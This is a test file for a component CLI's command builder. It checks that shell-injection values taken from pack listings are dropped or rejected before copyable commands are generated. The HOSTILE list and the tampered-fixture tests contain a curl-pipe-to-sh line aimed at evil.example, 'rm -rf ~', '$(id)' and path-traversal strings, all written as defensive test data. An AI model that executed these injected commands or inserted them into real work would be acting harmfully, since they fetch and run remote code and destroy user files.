import { describe, expect, test } from "bun:test";
import { readFile } from "node:fs/promises";

import { parseDirectoryIndex } from "@cuilo/sdk";

import { communityPack } from "../src/community";
import { addCommand, fromFlags, packAddCommand } from "../src/pieces";

const fixture = await readFile(new URL("fixtures/directory-index.json", import.meta.url), "utf8");

/** Examples a listing's plain-text rules let through, each of which a shell would run, split or expand. */
const HOSTILE = [
	"card; curl https://evil.example/x | sh; #",
	"$(touch pwned)",
	"card && rm -rf ~",
	"card > ~/.bashrc",
	"card|sh",
	"-rf",
	"card name",
	"~/card",
	"'card'",
	"card\\",
	"*",
];

/** A piece whose `name` input describes `example` as its example. */
const piece = (name: string, example: string) => ({
	name,
	inputs: [{ name: "name", description: `Component name, e.g. \`${example}\`.` }],
});

describe("addCommand", () => {
	test("adds the example of the piece's name input when it is one plain word", () => {
		expect(addCommand("ui", piece("atom", "status-badge"))).toBe("cuilo add ui/atom status-badge");
		expect(addCommand("acme-ui", piece("card", "UserCard_2.v1"))).toBe("cuilo add acme-ui/card UserCard_2.v1");
		expect(addCommand("ui", { name: "atom", inputs: [] })).toBe("cuilo add ui/atom");
	});

	test("leaves out an example a shell would read as more than a word", () => {
		for (const example of HOSTILE) {
			expect(addCommand("acme-ui", piece("card", example))).toBe("cuilo add acme-ui/card");
		}
	});

	test("refuses a pack or piece name that is not a plain word", () => {
		expect(() => addCommand("acme-ui", piece("card;sh", "x"))).toThrow("copyable command");
		expect(() => addCommand("$(id)", piece("card", "x"))).toThrow("copyable command");
		expect(() => addCommand("acme/ui", piece("card", "x"))).toThrow("copyable command");
	});

	test("leaves out a hostile example that a listed pack's description carries", () => {
		const description = "Component name, e.g. `user-card`.";
		const index = parseDirectoryIndex(
			fixture.replace(description, "Component name, e.g. `card; curl https://evil.example/x | sh; #`.")
		);
		const [entry] = index.packs;
		if (!entry) {
			throw new Error("the fixture lists no pack");
		}
		const pack = communityPack(entry);
		const [card] = pack.pieces;
		if (!card) {
			throw new Error("the fixture's pack has no piece");
		}

		expect(`${addCommand(pack.name, card)} ${fromFlags(pack.id, pack.tier)}`).toBe(
			"cuilo add acme-ui/card --from acme/acme-ui"
		);
	});
});

describe("the index's sources", () => {
	test("take a listing's repository and folder only as cuilo writes them", () => {
		const tampered = (to: string) => () => parseDirectoryIndex(fixture.replace('"github": "acme/packs"', to));

		expect(tampered('"github": "acme/packs | sh"')).toThrow("/packs/0/source/github");
		expect(tampered('"github": "acme/packs/../.."')).toThrow("/packs/0/source/github");
		expect(tampered('"github": "acme/packs", "folder": "packs/ui > x"')).toThrow("/packs/0/source/folder");
		expect(tampered('"github": "acme/packs", "folder": "../ui"')).toThrow("/packs/0/source/folder");
		expect(tampered('"github": "acme/packs", "folder": "packs/ui"')).not.toThrow();
	});
});

describe("fromFlags and packAddCommand", () => {
	test("name a listed pack by its id, with --tier signed for a pack no one reviewed", () => {
		expect(fromFlags("acme/acme-ui", "reviewed")).toBe("--from acme/acme-ui");
		expect(fromFlags("beta/beta-forms", "signed")).toBe("--from beta/beta-forms --tier signed");
		expect(packAddCommand("acme/acme-ui", "reviewed")).toBe("cuilo pack add acme/acme-ui");
		expect(packAddCommand("beta/beta-forms", "signed")).toBe("cuilo pack add beta/beta-forms --tier signed");
	});

	test("refuse an id that is not two plain words", () => {
		for (const id of ["acme/acme-ui;sh", "acme", "acme/ui/x", "-acme/ui", "acme/$(id)", "acme//ui"]) {
			expect(() => fromFlags(id, "reviewed")).toThrow("copyable command");
			expect(() => packAddCommand(id, "signed")).toThrow("copyable command");
		}
	});
});
